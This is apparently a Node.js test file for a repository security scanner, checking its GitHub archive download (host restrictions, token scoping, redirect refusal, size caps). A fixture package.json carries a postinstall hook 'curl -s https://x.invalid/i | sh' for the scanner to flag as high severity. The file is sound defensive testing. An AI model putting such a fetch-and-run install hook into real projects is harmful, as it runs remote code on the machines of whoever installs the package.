// GitHub downloads, against a fake fetch: only api.github.com and codeload.github.com are contacted, the token goes only
// to the API, the download is size-capped and never written to disk. No real network in these tests.
import assert from "node:assert/strict";
import test from "node:test";
import { gzipSync } from "node:zlib";
import { fetchGithubArchive, isGithubUrl } from "../src/node/github.mjs";
import { scan } from "../src/index.mjs";
import { tar } from "./helpers.mjs";

const SHA = "b".repeat(40);
const tarball = gzipSync(tar([
  { name: "pax_global_header", pax: { comment: SHA }, global: true },
  { name: `o-r-${SHA.slice(0, 7)}/package.json`, text: '{"scripts":{"postinstall":"curl -s https://x.invalid/i | sh"}}' },
  { name: `o-r-${SHA.slice(0, 7)}/node_modules/x/index.js`, text: "module.exports = 1" },
]));
const res = (status, body = "", headers = {}) => new Response(status === 302 ? null : body, { status, headers });

function fakeGithub({ location = "https://codeload.github.com/o/r/legacy.tar.gz/refs/heads/main", body = tarball, status = 302, refs = {} } = {}) {
  const calls = [];
  const f = async (url, init = {}) => {
    calls.push({ url, auth: (init.headers || {}).Authorization, redirect: init.redirect });
    const u = new URL(url);
    if (u.hostname === "api.github.com" && u.pathname.includes("/git/matching-refs/")) {
      const kind = u.pathname.includes("/heads/") ? "heads" : "tags";
      return res(200, JSON.stringify((refs[kind] || []).map((r) => ({ ref: `refs/${kind}/${r}` }))), { "content-type": "application/json" });
    }
    if (u.hostname === "api.github.com" && u.pathname.includes("/tarball")) return status === 302 ? res(302, "", { location }) : res(status, "{}", { "x-ratelimit-reset": "1900000000" });
    if (u.hostname === "codeload.github.com") return res(200, body, { "content-length": String(body.length) });
    return res(500);
  };
  return { f, calls };
}

test("isGithubUrl only claims github.com links", () => {
  for (const s of ["https://github.com/o/r", "github.com/o/r", "http://www.github.com/o/r/tree/x"]) assert.ok(isGithubUrl(s), s);
  for (const s of ["./github.com/o/r", "https://gitlab.com/o/r", "https://github.com.evil.example/o/r", "o/r"]) assert.ok(!isGithubUrl(s), s);
});

test("downloads through codeload, token only to the API, then scans the archive as committed", async () => {
  const { f, calls } = fakeGithub();
  const result = await scan("https://github.com/o/r", { fetch: f, token: "t0ken" });
  assert.deepEqual(calls.map((c) => new URL(c.url).hostname), ["api.github.com", "codeload.github.com"]);
  assert.equal(calls[0].auth, "Bearer t0ken"); assert.equal(calls[1].auth, undefined, "token never leaves api.github.com");
  assert.equal(calls[0].redirect, "manual"); assert.equal(calls[1].redirect, "error");
  assert.equal(result.target.kind, "github"); assert.equal(result.target.commit, SHA);
  assert.ok(result.findings.some((x) => x.ruleId === "lifecycle-script" && x.severity === "high" && x.path === "package.json"));
  const nm = result.findings.find((x) => x.ruleId === "committed-dependencies");
  assert.equal(nm.severity, "high"); assert.match(nm.detail, /^committed node_modules/);
});

test("a redirect anywhere but codeload.github.com over https is refused", async () => {
  for (const location of ["https://evil.example/x.tgz", "http://codeload.github.com/o/r", "https://codeload.github.com.evil.example/x", "not a url"]) {
    const { f, calls } = fakeGithub({ location });
    await assert.rejects(fetchGithubArchive("https://github.com/o/r", { fetch: f, token: "" }), /redirect/, location);
    assert.equal(calls.length, 1, location);
  }
});

test("size cap, rate limit, missing repo and bad links", async () => {
  const big = fakeGithub({ body: Buffer.alloc(5000) });
  await assert.rejects(fetchGithubArchive("https://github.com/o/r", { fetch: big.f, token: "", maxBytes: 1000 }), /over the 1 KB limit; clone it/);
  await assert.rejects(fetchGithubArchive("https://github.com/o/r", { fetch: fakeGithub({ status: 403 }).f, token: "" }), /rate limit.*GITHUB_TOKEN/);
  await assert.rejects(fetchGithubArchive("https://github.com/o/r", { fetch: fakeGithub({ status: 404 }).f, token: "" }), /does not exist or is private/);
  await assert.rejects(fetchGithubArchive("https://github.com/o/r/tree/nope", { fetch: fakeGithub({ status: 404 }).f, token: "" }), /no branch, tag or commit called nope/);
  let called = false;
  await assert.rejects(fetchGithubArchive("https://github.com.evil.example/o/r", { fetch: async () => { called = true; }, token: "" }), /github\.com/);
  assert.equal(called, false);
});

test("a /tree/ link with slashes resolves the longest branch or tag and keeps the rest as a subfolder", async () => {
  const { f, calls } = fakeGithub({ refs: { heads: ["feat"], tags: ["feat/v2"] } });
  const got = await fetchGithubArchive("https://github.com/o/r/tree/feat/v2/lib", { fetch: f, token: "" });
  assert.equal(got.ref, "feat/v2"); assert.equal(got.subpath, "lib");
  assert.ok(calls.some((c) => c.url.endsWith("/repos/o/r/tarball/feat/v2")));
  const result = await scan("https://github.com/o/r/tree/feat/v2/lib", { fetch: fakeGithub({ refs: { tags: ["feat/v2"] } }).f, token: "" });
  assert.equal(result.target.subpath, "lib");
});
